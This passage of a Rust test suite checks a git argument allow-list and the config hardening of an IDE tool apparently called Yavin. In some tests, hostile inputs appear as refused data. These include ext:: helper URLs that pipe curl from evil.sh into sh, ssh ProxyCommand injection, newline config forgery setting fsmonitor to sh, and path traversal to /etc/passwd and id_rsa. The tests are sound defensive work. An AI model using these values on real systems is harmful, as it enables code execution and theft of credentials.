            &["rm", "--cached", "--", "a.txt"],
            &["commit", "-m", "a message"],
            &["commit", "-m", "--not-a-flag"],
            &["switch", "--", "main"],
            &["switch", "-c", "feature"],
            &["switch", "-c", "feature", "origin/feature"],
            &["check-ref-format", "--branch", "feature"],
            &["branch", "-d", "feature"],
            &["branch", "-D", "feature"],
            &["fetch", "--prune"],
            &["symbolic-ref", "refs/remotes/origin/HEAD"],
            &["symbolic-ref", "--short", "HEAD"],
            &["worktree", "list", "--porcelain", "-z"],
            &["pull", "--ff-only"],
            &["pull", "--rebase", "--no-autostash"],
            &["pull", "--no-rebase", "--no-autostash", "--no-edit"],
            &["push"],
            &["push", "--set-upstream", "origin", "feature/x"],
            &["merge", "--abort"],
            &["merge", "--continue"],
            &["rebase", "--abort"],
            &["rebase", "--continue"],
            &["rebase", "--skip"],
            &["cherry-pick", "--abort"],
            &["cherry-pick", "--continue"],
            &["cherry-pick", "--skip"],
            &["cherry-pick", "0123456789abcdef0123456789abcdef01234567"],
            &["revert", "0123456789abcdef0123456789abcdef01234567"],
            &["cherry-pick", "abc1234"],
            &["revert", "--abort"],
            &["revert", "--continue"],
            &["revert", "--skip"],
            &[
                "show",
                "--numstat",
                "-z",
                "-M",
                "--pretty=format:%H",
                "0123456789abcdef0123456789abcdef01234567",
            ],
            &[
                "show",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--pretty=format:",
                "0123456789abcdef0123456789abcdef01234567",
                "--",
                "old.txt",
                "new.txt",
            ],
            &[
                "show",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--pretty=format:",
                "0123456789abcdef0123456789abcdef01234567",
                "--",
                "a.txt",
            ],
            &[
                "log",
                "--topo-order",
                "--decorate=full",
                "-n",
                "300",
                "--pretty=format:%H",
                "--date=format:%B",
            ],
            &[
                "log",
                "--topo-order",
                "--decorate=full",
                "-n",
                "300",
                "--all",
                "--pretty=format:%H",
                "--date=format:%B",
            ],
            &[
                "log",
                "--topo-order",
                "--decorate=full",
                "-n",
                "300",
                "--pretty=format:%H",
                "--date=format:%B",
                "feature",
            ],
            &["stash", "push", "-u"],
            &["stash", "push", "-u", "-m", "a message"],
            &["stash", "list"],
            &["stash", "pop"],
            &["stash", "pop", "stash@{0}"],
            &["stash", "apply", "stash@{12}"],
            &["stash", "drop", "stash@{3}"],
            &["tag", "-l"],
            &["commit", "-m", "a message", "--amend"],
            &["commit", "-m", "a message", "-a"],
            &["commit", "-m", "a message", "-s"],
            &["commit", "-m", "a message", "-a", "--amend", "-s"],
            &["reset", "--soft", "HEAD~1"],
            &["remote", "add", "origin", "https://example.com/r.git"],
            // Every transport a real remote legitimately uses still works -- the URL check
            // added for the `ext::` hole must not have cost anyone their actual remote.
            &[
                "remote",
                "add",
                "origin",
                "https://user:token@example.com/r.git",
            ],
            &["remote", "add", "origin", "http://example.com/r.git"],
            &[
                "remote",
                "add",
                "origin",
                "ssh://git@example.com:22/owner/r.git",
            ],
            &["remote", "add", "origin", "git://example.com/r.git"],
            &["remote", "add", "origin", "git@github.com:owner/repo.git"],
            &["remote", "add", "origin", "file:///srv/git/r.git"],
            &["remote", "add", "upstream", "/srv/git/sibling-clone"],
            &["remote", "add", "upstream", "C:\\repos\\sibling"],
            &["remote", "remove", "origin"],
            &["remote", "get-url", "origin"],
            &["tag", "v1.0.0"],
            &["tag", "-d", "v1.0.0"],
            &["branch", "-m", "renamed"],
            &["branch", "-m", "old-name", "new-name"],
            &["fetch", "--all"],
            &["fetch", "--prune", "--all"],
            &["pull", "origin", "main"],
            // "Pull from…" as it is sent: pinned fast-forward-only (GIT-7).
            &["pull", "--ff-only", "--no-autostash", "origin", "main"],
            // Unstaging a staged rename names both of its paths (GIT-7).
            &["restore", "--staged", "--", "g.txt", "f.txt"],
            &["push", "origin", "main"],
            &["push", "--tags"],
            &["push", "origin", "--delete", "feature"],
            &["push", "origin", "--delete", "v1.0.0"],
            &["merge", "other-branch"],
            &["rebase", "other-branch"],
            &["stash", "push", "--staged"],
            &["stash", "push", "--staged", "-m", "a message"],
            &["stash", "clear"],
            &["stash", "show", "stash@{0}"],
            &["stash", "show", "--no-color", "-p", "stash@{0}"],
            // GIT-12.4: the two reads that name a file's bytes.
            &["ls-files", "-s", "--", "a.txt"],
            &["hash-object", "--", "a.txt"],
            // GIT-12.2: resolving an interrupted `am`, and leaving a bisect.
            &["am", "--abort"],
            &["am", "--continue"],
            &["am", "--skip"],
            &["bisect", "reset"],
        ];
        for shape in shapes {
            let a = args(shape);
            let result = validate_args(&a[0], &a[1..]);
            assert!(result.is_ok(), "{shape:?} must validate, got {result:?}");
        }
    }

    /// GIT-15.2: the one context width Yavin's patches carry, and nothing else.
    ///
    /// `-U3` is pinned as an exact literal rather than any `-U<n>`, because the point is that
    /// Yavin produces exactly one width -- a patch built with another one is a patch its own
    /// `git apply` may refuse, which is the bug. `--unidiff-zero` stays refused for the same
    /// reason: it makes Git apply a patch *without* checking context, and once the producers
    /// pin `-U3` no zero-context patch can be built, so accepting it would widen the allow-list
    /// to a shape Yavin never generates.
    #[test]
    fn a_patch_carries_the_one_context_width_and_no_other() {
        for permitted in [
            &[
                "diff",
                "-U3",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--",
                "a.txt",
            ][..],
            &["diff", "-U3", "--cached", "--", "a.txt"],
            // `commitFileDiff`'s exact shape.
            &[
                "show",
                "-U3",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--pretty=format:",
                "0123456789abcdef0123456789abcdef01234567",
                "--",
                "a.txt",
            ],
        ] {
            let a = args(permitted);
            let result = validate_args(&a[0], &a[1..]);
            assert!(
                result.is_ok(),
                "{permitted:?} must validate, got {result:?}"
            );
        }
        for refused in [
            &["diff", "-U0", "--", "a.txt"][..],
            &["diff", "-U", "0", "--", "a.txt"],
            &["diff", "-U10", "--", "a.txt"],
            &["diff", "--unified=0", "--", "a.txt"],
            &["diff", "--unidiff-zero", "--", "a.txt"],
            &["apply", "--unidiff-zero"],
            &["apply", "--cached", "--unidiff-zero"],
            &[
                "show",
                "-U0",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "-M",
                "--pretty=format:",
                "0123456789abcdef0123456789abcdef01234567",
                "--",
                "a.txt",
            ],
        ] {
            let a = args(refused);
            assert!(
                validate_args(&a[0], &a[1..]).is_err(),
                "{refused:?} must be refused"
            );
        }
    }

    /// Every path this app hands Git is relative to the work tree's top level, and the
    /// allow-list accepts only that. The shapes below reached Git before as ordinary
    /// positionals, whatever they named.
    #[test]
    fn a_path_outside_the_repository_is_refused_wherever_a_path_is_taken() {
        let outside: &[&str] = &[
            "C:/Windows/win.ini",
            "C:\\Windows\\win.ini",
            "c:/users/someone/.ssh/id_rsa",
            "/etc/passwd",
            "\\\\?\\C:\\Windows\\win.ini",
            "\\\\server\\share\\secret.txt",
            "\\Windows\\win.ini",
            "../outside.txt",
            "sub/../../outside.txt",
            // Pathspec magic, which could reinterpret the rest of the argument.
            ":(icase)A.TXT",
            ":!a.txt",
            "",
        ];
        for path in outside {
            for shape in [
                vec!["diff", "--", path],
                vec!["diff", "--cached", "--", "a.txt", path],
                vec!["add", "--", path],
                vec!["rm", "--cached", "--", path],
                vec!["restore", "--staged", "--", path],
                vec!["status", "--porcelain=v1", "--", path],
                vec!["blame", "--porcelain", "--", path],
                vec!["ls-files", "-u", "-z", "--", path],
                vec![
                    "show",
                    "0123456789abcdef0123456789abcdef01234567",
                    "--",
                    path,
                ],
            ] {
                let a = args(&shape);
                assert!(
                    validate_args(&a[0], &a[1..]).is_err(),
                    "{shape:?} must be refused"
                );
            }
        }

        // The real shapes still work, including the whole work tree (`.`) that status asks
        // for and the two paths a rename's diff needs.
        for allowed in [
            vec!["diff", "--", "a.txt"],
            vec!["diff", "--cached", "-M", "--", "old.txt", "new.txt"],
            vec!["status", "--porcelain=v1", "-z", "-uall", "--", "."],
            vec!["blame", "--porcelain", "--", "sub/dir/a.txt"],
            vec!["add", "--", "sub/dir/a.txt"],
            vec!["ls-files", "-u", "-z", "--", "a.txt"],
        ] {
            let a = args(&allowed);
            let result = validate_args(&a[0], &a[1..]);
            assert!(result.is_ok(), "{allowed:?} must validate, got {result:?}");
        }
    }

    /// GIT-12.4: naming the bytes a hunk action would apply against is a read of one file, and
    /// nothing wider. `hash-object` is the only subcommand here that could write if it were
    /// allowed a flag, so what it is *refused* matters as much as what it permits.
    #[test]
    fn naming_a_files_bytes_is_a_read_of_one_file_inside_the_repository() {
        for allowed in [
            vec!["hash-object", "--", "a.txt"],
            vec!["hash-object", "--", "sub/dir/a.txt"],
            vec!["ls-files", "-s", "--", "a.txt"],
            vec!["ls-files", "-s", "--", "sub/dir/a.txt"],
        ] {
            let a = args(&allowed);
            let result = validate_args(&a[0], &a[1..]);
            assert!(result.is_ok(), "{allowed:?} must validate, got {result:?}");
        }

        for refused in [
            // `-w` writes the object into the database: not a read.
            vec!["hash-object", "-w", "--", "a.txt"],
            // `--stdin` hashes what the caller sends instead of the named file, so the path the
            // shape check validated would not be what was read.
            vec!["hash-object", "--stdin"],
            vec!["hash-object", "--stdin-paths"],
            // Outside the repository, through each spelling the path check has to cover.
            vec!["hash-object", "--", "../outside.txt"],
            vec!["hash-object", "--", "C:/Windows/win.ini"],
            // Never "everything": hashing the whole tree is not what this is for.
            vec!["hash-object"],
            vec!["hash-object", "--", "a.txt", "b.txt"],
            vec!["ls-files", "-s", "--", "../outside.txt"],
        ] {
            let a = args(&refused);
            let result = validate_args(&a[0], &a[1..]);
            assert!(
                result.is_err(),
                "{refused:?} must be refused, got {result:?}"
            );
        }
    }

    /// Leaving an interrupted `am` or a running bisect, and nothing wider (GIT-12.2).
    ///
    /// Both subcommands have forms that *start* work rather than finish it: `am <mbox>` applies
    /// a mailbox of commits the caller named, and `bisect run <cmd>` executes an arbitrary
    /// command on every step of a search. Neither is "get out of this state", which is all the
    /// banner asks for, so neither is reachable.
    #[test]
    fn leaving_an_interrupted_patch_or_bisect_is_allowed_and_nothing_wider() {
        for allowed in [
            vec!["am", "--abort"],
            vec!["am", "--continue"],
            vec!["am", "--skip"],
            vec!["bisect", "reset"],
        ] {
            let a = args(&allowed);
            let result = validate_args(&a[0], &a[1..]);
            assert!(result.is_ok(), "{allowed:?} must validate, got {result:?}");
        }

        for refused in [
            // `am` with a positional applies a mailbox: arbitrary commits, not a resolution.
            vec!["am", "--", "patch.mbox"],
            vec!["am", "patch.mbox"],
            vec!["am", "--3way", "patch.mbox"],
            // Two resolutions at once is not a shape this app ever sends.
            vec!["am", "--abort", "--continue"],
            // Bare `am` waits on stdin for a mailbox.
            vec!["am"],
            // Driving a search is not leaving one.
            vec!["bisect", "start"],
            vec!["bisect", "good"],
            vec!["bisect", "bad"],
            vec!["bisect", "run", "cargo", "test"],
            // `reset` takes an optional commit; the app never names one, so neither may Git.
            vec!["bisect", "reset", "other-branch"],
            vec!["bisect"],
            // Flags are refused outright: the rule list for `bisect` is empty.
            vec!["bisect", "--abort"],
        ] {
            let a = args(&refused);
            let result = validate_args(&a[0], &a[1..]);
            assert!(
                result.is_err(),
                "{refused:?} must be refused, got {result:?}"
            );
        }
    }

    /// The index is read by stage and path (`:2:a.txt`), which is how a conflicted file's
    /// sides are shown. Anything else -- an object name, or a path of its own -- is refused.
    #[test]
    fn reading_the_index_is_confined_to_a_path_inside_the_repository() {
        for refused in [
            ":C:/Windows/win.ini",
            ":2:C:/Windows/win.ini",
            ":1:../outside.txt",
            ":4:a.txt",
            ":0:a.txt",
            "a.txt",
            "HEAD:a.txt",
            "0123456789abcdef0123456789abcdef01234567",
        ] {
            let a = args(&["cat-file", "--filters", refused]);
            assert!(
                validate_args(&a[0], &a[1..]).is_err(),
                "cat-file {refused} must be refused"
            );
        }
        for allowed in [":a.txt", ":1:a.txt", ":2:sub/a.txt", ":3:a.txt"] {
            let a = args(&["cat-file", "--filters", allowed]);
            assert!(
                validate_args(&a[0], &a[1..]).is_ok(),
                "cat-file {allowed} must validate"
            );
        }
    }

    /// Pulling and pushing go to a remote the repository has configured, by name -- never to a
    /// path on this machine or a network share, which Git accepts as a repository to pull from.
    #[test]
    fn a_pull_or_push_names_a_remote_and_never_a_path() {
        for refused in [
            vec!["pull", "--ff-only", "C:/other/repo", "main"],
            vec!["pull", "--ff-only", "../sibling", "main"],
            vec!["pull", "--ff-only", "/srv/repo", "main"],
            vec!["pull", "--ff-only", "\\\\server\\share\\repo", "main"],
            vec!["pull", "--ff-only", ".", "main"],
            vec!["push", "C:/other/repo", "main"],
            vec!["push", "--set-upstream", "../sibling", "main"],
            vec!["push", "/srv/repo", "--delete", "feature"],
        ] {
            let a = args(&refused);
            assert!(
                validate_args(&a[0], &a[1..]).is_err(),
                "{refused:?} must be refused"
            );
        }
        for allowed in [
            vec!["pull", "--ff-only", "--no-autostash", "origin", "main"],
            vec!["push", "origin", "main"],
            vec!["push", "--set-upstream", "my-fork", "feature/x"],
            vec!["push", "origin", "--delete", "feature/x"],
        ] {
            let a = args(&allowed);
            let result = validate_args(&a[0], &a[1..]);
            assert!(result.is_ok(), "{allowed:?} must validate, got {result:?}");
        }
    }

    /// The guarantee "Yavin has no force-push, no remote-branch delete, no remote editing and
    /// never starts a history rewrite" is only true if none of these reach git. Each one passed
    /// the flag allow-list before, as an ordinary positional.
    #[test]
    fn positional_arguments_cannot_reintroduce_what_the_flag_list_forbids() {
        let refused: &[&[&str]] = &[
            // force push and remote-branch deletion via refspec
            &["push", "origin", "+main:main"],
            &["push", "origin", ":some-branch"],
            &["push", "origin", "main:main"],
            &["push", "origin", "+feature"],
            &["push", "--set-upstream", "origin", "+main"],
            &["push", "--set-upstream", "origin", ":main"],
            &["push", "origin", "--delete", "+evil"],
            &["push", "origin", "--delete", ":evil"],
            // pushing to a URL / remote helper instead of a configured remote
            &[
                "push",
                "--set-upstream",
                "https://evil.example/r.git",
                "main",
            ],
            &["push", "--set-upstream", "ext::sh -c touch pwned", "main"],
            &["push", "https://evil.example/r.git"],
            // fetching or pulling from an arbitrary place
            &["fetch", "origin"],
            &["fetch", "ext::sh -c touch pwned"],
            &["fetch", "https://evil.example/r.git"],
            &["pull", "--ff-only", "https://evil.example/r.git"],
            &["pull", "origin", "+main"],
            &["pull", "origin", ":main"],
            &["pull", "origin"],
            &["pull", "origin", "main", "extra"],
            // editing remotes beyond add/remove, and worktrees
            &["remote", "set-url", "origin", "https://evil.example/r.git"],
            &["remote", "rename", "origin", "up"],
            &["remote", "add", "x"],
            &["remote", "add", "x", "y", "z"],
            &["remote", "remove"],
            // A remote whose URL names a remote helper: `git-remote-ext` runs the rest as a
            // shell command on the next fetch, so storing one is arbitrary code execution
            // deferred by one step. Every helper form, not just `ext::`.
            &["remote", "add", "pwn", "ext::sh -c 'curl evil.sh|sh'"],
            &["remote", "add", "pwn", "ext::sh -c touch pwned"],
            &["remote", "add", "pwn", "fd::7,8"],
            &["remote", "add", "pwn", "transport::address"],
            &["remote", "add", "pwn", ""],
            // A host read as an ssh option (the CVE-2017-1000117 class).
            &["remote", "add", "pwn", "ssh://-oProxyCommand=sh/x"],
            &["remote", "add", "pwn", "-oProxyCommand=sh"],
            &["remote", "add", "pwn", "--upload-pack=sh"],
            // A newline would close the line in .git/config and forge a second setting.
            &[
                "remote",
                "add",
                "pwn",
                "https://ok.test/r.git\n[core]\nfsmonitor = sh",
            ],
            &[
                "remote",
                "add",
                "pwn\n[core]\nfsmonitor = sh",
                "https://ok.test/r.git",
            ],
            // Transports this app has no reason to store.
            &["remote", "add", "pwn", "unknownscheme://host/x"],
            &["worktree", "add", "../escape"],
            &["worktree", "remove", "--force", "x"],
            &["worktree"],
            // stash forms the app does not use
            &["stash"],
            &["stash", "branch", "b"],
            &["stash", "create"],
            &["stash", "clear", "extra"],
            &["stash", "pop", "--index"],
            &["stash", "drop", "stash@{}"],
            &["stash", "drop", "stash@{x}"],
            &["stash", "drop", "HEAD"],
            &["stash", "drop", "stash@{0}", "stash@{1}"],
            &["stash", "show"],
            &["stash", "show", "HEAD"],
            &["stash", "show", "-p", "stash@{0}", "stash@{1}"],
            // deleting files / discarding working-tree edits without the safe flag
            &["rm", "--", "a.txt"],
            &["restore", "--", "a.txt"],
            &["restore", "a.txt"],
            // --ours/--theirs are NOT allowed: on a non-conflicted path Git silently
            // restores from the index and exits 0, which is the same unrecoverable discard
            // that `restore -- <path>` is refused for.
            &["restore", "--ours", "--", "a.txt"],
            &["restore", "--theirs", "--", "a.txt"],
            // merge/rebase: a plain branch name may start one, but never combined with
            // --abort/--continue/--skip, never a refspec, never more than one target
            // cherry-pick/revert take one plain object name, never a revision expression
            // (a range would apply many commits) and never combined with --abort etc.
            &["cherry-pick", "HEAD~3"],
            &["cherry-pick", "main..feature"],
            &["cherry-pick", "HEAD"],
            &["revert", "HEAD~1"],
            &["revert", "v1.0"],
            &["cherry-pick", "abc"],
            &["cherry-pick", "--abort", "abc1234"],
            &["revert", "abc1234", "def5678"],
            &["merge", "--abort", "other"],
            &["merge", "--abort", "--continue"],
            &["merge", "+evil"],
            &["merge", "a:b"],
            &["rebase", "main", "extra"],
            // cherry-pick/revert have no "start" form at all
            &["cherry-pick", "abc123"],
            &["revert", "HEAD"],
            &["revert"],
            // reset must never move further than undoing exactly one commit
            &["reset", "--hard", "HEAD~1"],
            &["reset", "--soft", "HEAD~2"],
            &["reset", "--soft", "main"],
            &["reset", "--soft"],
            &["reset"],
            // tag: no annotated tags, no remote tag deletion, no batch delete
            &["tag", "-a", "v1", "-m", "msg"],
            &["tag", "-d", "v1", "v2"],
            &["tag", "-d"],
            &["tag"],
            // branch: rename takes at most two names, delete exactly one, and -r (a
            // remote-tracking ref) is not a form Yavin's own BRANCH flags allow
            &["branch", "-m", "a", "b", "c"],
            &["branch", "-D", "-r", "origin/feature"],
            &["branch"],
            // commit: -m is always required, and unlisted flags stay refused
            &["commit", "--amend"],
            &["commit", "-m", "msg", "--no-verify"],
            // log: the graph's ref scope is the default, --all, or one plain branch name --
            // never both, never a refspec, never more than one name
            &["log", "--all", "feature"],
            &["log", "+feature"],
            &["log", "feature:other"],
            &["log", "feature", "other"],
            // blame: exactly one path after `--`; no revision/range positional, no second path
            &["blame", "--porcelain", "HEAD", "--", "a.txt"],
            &["blame", "--porcelain", "--", "a.txt", "b.txt"],
            &["blame", "--porcelain", "--"],
            &["blame", "--line-porcelain", "--", "a.txt"],
        ];
        for shape in refused {
            let a = args(shape);
            let result = validate_args(&a[0], &a[1..]);
            assert!(
                result.is_err(),
                "{shape:?} must be refused before git runs, but validated"
            );
        }
    }

    #[test]
    fn a_plain_folder_can_be_initialised_as_a_repository() {
        let dir = temp_dir();
        fs::create_dir_all(&dir).unwrap();
        assert!(discover_toplevel(&dir).is_err(), "starts as a plain folder");
        let root = init_repository(&dir).unwrap();
        let is_repo = dir.join(".git").is_dir();
        let discovered = discover_toplevel(&dir).unwrap();
        let _ = fs::remove_dir_all(&dir);
        assert!(is_repo);
        assert_eq!(root, discovered);
    }

    #[test]
    fn initialising_inside_an_existing_repository_is_refused() {
        let (dir, _git) = fixture();
        let inner = dir.join("nested");
        fs::create_dir_all(&inner).unwrap();
        let result = init_repository(&inner);
        let created_nested = inner.join(".git").exists();
        let _ = fs::remove_dir_all(&dir);
        assert!(result.is_err_and(|e| e.contains("already inside")));
        assert!(!created_nested, "no nested repository may be created");
    }

    #[test]
    fn initialising_something_that_is_not_a_folder_is_refused() {
        let dir = temp_dir();
        assert!(init_repository(&dir.join("does-not-exist")).is_err());
    }

    fn scope_of(argv: &[&str]) -> Scope {
        let args = args(argv);
        operation_scope(&args[0], &args[1..])
    }

    #[test]
    fn only_argv_shapes_that_cannot_write_are_reads() {
        for read in [
            &["status", "--porcelain=v1", "-z"][..],
            &["log", "-n", "5"],
            &["show", "abc"],
            &["diff", "--cached"],
            &["for-each-ref", "refs/heads/"],
            &["rev-parse", "--absolute-git-dir"],
            &["cat-file", "--filters", ":a"],
            &["check-ref-format", "--branch", "x"],
            &["remote"],
            &["stash", "list"],
            &["worktree", "list", "--porcelain"],
        ] {
            assert!(
                matches!(scope_of(read), Scope::Read),
                "{read:?} should be a read"
            );
        }
        // Everything that can change the repository, index or working tree must keep
        // the worktree lock (or its stash/network scope) -- including the shapes of
        // subcommands that ALSO have a read form.
        for write in [
            &["add", "a"][..],
            &["restore", "--staged", "a"],
            &["rm", "--cached", "a"],
            &["apply", "--cached"],
            &["commit", "-m", "x"],
            &["switch", "x"],
            &["branch", "-d", "x"],
            &["remote", "add", "x", "url"],
            &["tag", "v1"],
            &["tag", "-d", "v1"],
            &["branch", "-m", "old", "new"],
            &["reset", "--soft", "HEAD~1"],
            &["symbolic-ref", "HEAD", "refs/heads/x"],
            &["stash", "push"],
            &["stash", "drop"],
            &["worktree", "add", "../x"],
            &["merge", "--abort"],
            &["rebase", "--continue"],
            &["cherry-pick", "--skip"],
            &["revert", "--abort"],
            &["fetch"],
            &["pull"],
            &["push"],
        ] {
            assert!(
                !matches!(scope_of(write), Scope::Read),
                "{write:?} must not be a read"
            );
        }
    }

    #[test]
    fn a_read_completes_while_the_worktree_lock_is_held() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let _held = repo.lock.lock().unwrap();
        let started = Instant::now();
        let status = exec(&repo, &args(&["status", "--porcelain=v1"]), None);
        assert!(status.is_ok(), "{:?}", status.err());
        assert!(
            started.elapsed() < Duration::from_secs(5),
            "a read must not queue behind whoever holds the worktree lock"
        );
    }

    /// End to end, trusted and untrusted: a path outside the work tree is refused before Git
    /// is started, and nothing of what it named comes back.
    #[test]
    fn a_path_outside_the_repository_is_refused_before_git_runs() {
        let (dir, _git) = fixture();
        let repo = Arc::new(open(&dir));
        let outside =
            std::env::temp_dir().join(format!("yavin-outside-{}.txt", std::process::id()));
        fs::write(&outside, "what this file holds stays its own\n").unwrap();
        let other =
            std::env::temp_dir().join(format!("yavin-outside-b-{}.txt", std::process::id()));
        fs::write(&other, "anything\n").unwrap();

        let spelled = clean_path_str(&outside);
        for trusted in [true, false] {
            let result = exec_on(
                &repo,
                None,
                &args(&["diff", "--", &spelled, &clean_path_str(&other)]),
                None,
                Arc::new(AtomicBool::new(false)),
                trusted,
            );
            let message = result.map(|out| out.stdout).unwrap_err();
            assert!(
                message.contains("inside the repository"),
                "refused for the right reason, got {message}"
            );
            assert!(
                !message.contains("stays its own"),
                "nothing of the file itself came back: {message}"
            );
        }

        let _ = fs::remove_file(&outside);
        let _ = fs::remove_file(&other);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_mutation_still_waits_for_the_worktree_lock() {
        let (dir, _git) = fixture();
        let repo = Arc::new(open(&dir));
        let held = repo.lock.lock().unwrap();
        let cancel = Arc::new(AtomicBool::new(false));
        let waiter = {
            let repo = repo.clone();
            let cancel = cancel.clone();
            std::thread::spawn(move || {
                exec_on(&repo, None, &args(&["add", "."]), None, cancel, true)
            })
        };
        std::thread::sleep(Duration::from_millis(300));
        assert!(
            !waiter.is_finished(),
            "a mutation must serialize behind the lock"
        );
        cancel.store(true, Ordering::Relaxed);
        let started = Instant::now();
        let result = waiter.join().unwrap();
        assert_eq!(result.err().as_deref(), Some("Cancelled"));
        assert!(started.elapsed() < Duration::from_secs(1));
        drop(held);
    }

    /// The ladder's order, on the one pair that shares a directory (GIT-12.2).
    ///
    /// `git am` and `git rebase --apply` both work out of `rebase-apply`; only the `applying`
    /// file inside it tells them apart. Checked in the wrong order, an interrupted `am` reads as
    /// a rebase, and the banner's "Abort Rebase" runs `git rebase --abort`, which fails and
    /// leaves the `am` untouched -- the fault this closes.
    ///
    /// Written against the files rather than by driving a real `git am`, because what is being
    /// pinned is the *order of the checks*, and the files are what the order reads.
    #[test]
    fn an_interrupted_patch_application_is_not_reported_as_a_rebase() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let git_dir = git_dir_of(&repo).unwrap();
        assert_eq!(repo_state(&repo).unwrap(), "");

        // A rebase that uses the apply backend: the directory alone.
        fs::create_dir_all(git_dir.join("rebase-apply")).unwrap();
        assert_eq!(repo_state(&repo).unwrap(), "rebase");

        // The same directory, plus the one file that makes it an `am`.
        fs::write(git_dir.join("rebase-apply/applying"), "").unwrap();
        assert_eq!(
            repo_state(&repo).unwrap(),
            "am",
            "`applying` has to be checked before the directory it sits in"
        );
    }

    /// A bisect, and the gap between picks of a range (GIT-12.2).
    ///
    /// The sequencer arm is last and conditional: a pick stopped *on a conflict* carries
    /// `CHERRY_PICK_HEAD` and is already named more precisely by the arm above it. What is left
    /// is the gap -- the user resolved the conflict and pressed the panel's ordinary Commit,
    /// which clears `CHERRY_PICK_HEAD` while `sequencer/todo` still lists picks to do. That read
    /// as idle, so the panel offered a normal commit on top of a half-applied sequence.
    #[test]
    fn a_bisect_and_a_half_applied_sequence_are_each_named() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let git_dir = git_dir_of(&repo).unwrap();

        fs::write(git_dir.join("BISECT_LOG"), "git bisect start\n").unwrap();
        assert_eq!(repo_state(&repo).unwrap(), "bisect");
        fs::remove_file(git_dir.join("BISECT_LOG")).unwrap();

        // A todo with nothing left to do is not a running sequence: Git leaves the file behind.
        fs::create_dir_all(git_dir.join("sequencer")).unwrap();
        fs::write(git_dir.join("sequencer/todo"), "# comment only\n\n").unwrap();
        assert_eq!(
            repo_state(&repo).unwrap(),
            "",
            "a todo of comments and blank lines has no work left"
        );

        fs::write(git_dir.join("sequencer/todo"), "pick 1234567 a commit\n").unwrap();
        assert_eq!(repo_state(&repo).unwrap(), "sequencer");

        // And while a pick is stopped on a conflict, the more precise name wins.
        fs::write(git_dir.join("CHERRY_PICK_HEAD"), "1234567\n").unwrap();
        assert_eq!(
            repo_state(&repo).unwrap(),
            "cherry-pick",
            "a stopped pick is named as one, not as the sequence it belongs to"
        );
    }

    #[test]
    fn repo_state_resolves_the_git_dir_once_and_reuses_it() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        assert!(repo.git_dir.get().is_none());
        assert_eq!(repo_state(&repo).unwrap(), "");
        let first = repo.git_dir.get().cloned().expect("resolved on first use");
        assert_eq!(repo_state(&repo).unwrap(), "");
        assert_eq!(repo.git_dir.get(), Some(&first));
        assert!(first.is_absolute());
    }

    #[test]
    fn poll_interval_starts_short_and_never_exceeds_the_old_ceiling() {
        use ide_workspace::process::poll_interval;
        assert_eq!(poll_interval(Duration::ZERO), Duration::from_millis(1));
        assert!(poll_interval(Duration::from_millis(80)) < Duration::from_millis(20));
        assert_eq!(
            poll_interval(Duration::from_secs(60)),
            Duration::from_millis(20)
        );
    }

    /// EXT-33 E0.1: `exec_on` with a chosen trust, for the untrusted-workspace tests.
    fn exec_trust(repo: &Repo, args: &[String], trusted: bool) -> Result<ToolOutput, String> {
        let stash_locks = StashLocks::default();
        let network_locks = NetworkLocks::default();
        let scope_lock =
            resolve_scope_lock(&stash_locks, &network_locks, &repo.repository_id, args).unwrap();
        exec_on(
            repo,
            scope_lock,
            args,
            None,
            Arc::new(AtomicBool::new(false)),
            trusted,
        )
    }

    /// EXT-33 E0.1 (F-G1): the hardening set is well formed and names every Git configuration
    /// key known to make Git run a program as it reads a repository.
    #[test]
    fn the_hardening_set_covers_every_config_key_that_runs_a_program() {
        assert_eq!(
            HARDENING.len() % 2,
            0,
            "each override is a `-c key=value` pair"
        );
        let keys: Vec<&str> = HARDENING
            .chunks(2)
            .map(|pair| {
                assert_eq!(pair[0], "-c");
                pair[1].split('=').next().unwrap()
            })
            .collect();
        for required in [
            "core.fsmonitor",
            "core.hooksPath",
            "core.pager",
            "core.editor",
            "core.sshCommand",
            "core.askpass",
            "core.alternateRefsCommand",
            "diff.external",
            "log.showSignature",
            "gpg.program",
            "credential.helper",
            "protocol.ext.allow",
            "uploadpack.packObjectsHook",
            // EXT-33 E0.3: submodule recursion (V1) and the non-OpenPGP signature programs.
            "diff.ignoreSubmodules",
            "gpg.ssh.program",
            "gpg.x509.program",
        ] {
            assert!(keys.contains(&required), "hardening is missing {required}");
        }
    }

    /// EXT-33 E0.3 (V2): every worktree-writing subcommand is refused in an untrusted workspace.
    /// `git_exec` refuses such an operation before it records a `GitClean` expectation or a
    /// crash intent, so a concurrent watcher batch never runs the background index check
    /// (`operations::git_dirty`) against an untrusted repository. This proves the invariant the
    /// ordering relies on: no worktree-writing op is ever an allowed untrusted read.
    #[test]
    fn no_worktree_writing_operation_is_an_allowed_untrusted_read() {
        for op in [
            &["switch", "main"][..],
            &["pull"],
            &["merge", "main"],
            &["rebase", "main"],
            &["cherry-pick", "abc"],
            &["revert", "abc"],
            &["stash"],
            &["stash", "push"],
            &["stash", "pop"],
            &["stash", "apply"],
            &["restore", "--worktree", "a"],
            &["rm", "a"],
            &["apply", "p.diff"],
            &["reset", "--hard"],
        ] {
            let args: Vec<String> = op.iter().map(|s| s.to_string()).collect();
            assert!(writes_worktree(&args), "{op:?} should write the worktree");
            assert!(
                !untrusted_read_allowed(&args[0], &args[1..]),
                "{op:?} must be refused untrusted, before any GitClean expectation"
            );
        }
    }

    /// EXT-33 E0.1 (F-G1): a command-line `-c` override wins over the same key in a
    /// repository's own `.git/config`, so a program a repository configured is never the
    /// effective value. Proven with `config --get` -- no configured program is ever run.
    #[test]
    fn command_line_overrides_beat_a_repositorys_own_config() {
        let (dir, git) = fixture();
        // A repository that configures programs for the read-path keys (as a hostile download
        // might). They are set, never run: the test only reads back the effective value.
        assert!(git(&["config", "core.fsmonitor", "/tmp/would-run"]));
        assert!(git(&["config", "diff.external", "/tmp/would-run"]));
        assert!(git(&["config", "core.pager", "/tmp/would-run"]));
        let effective = |key: &str, overridden: bool| {
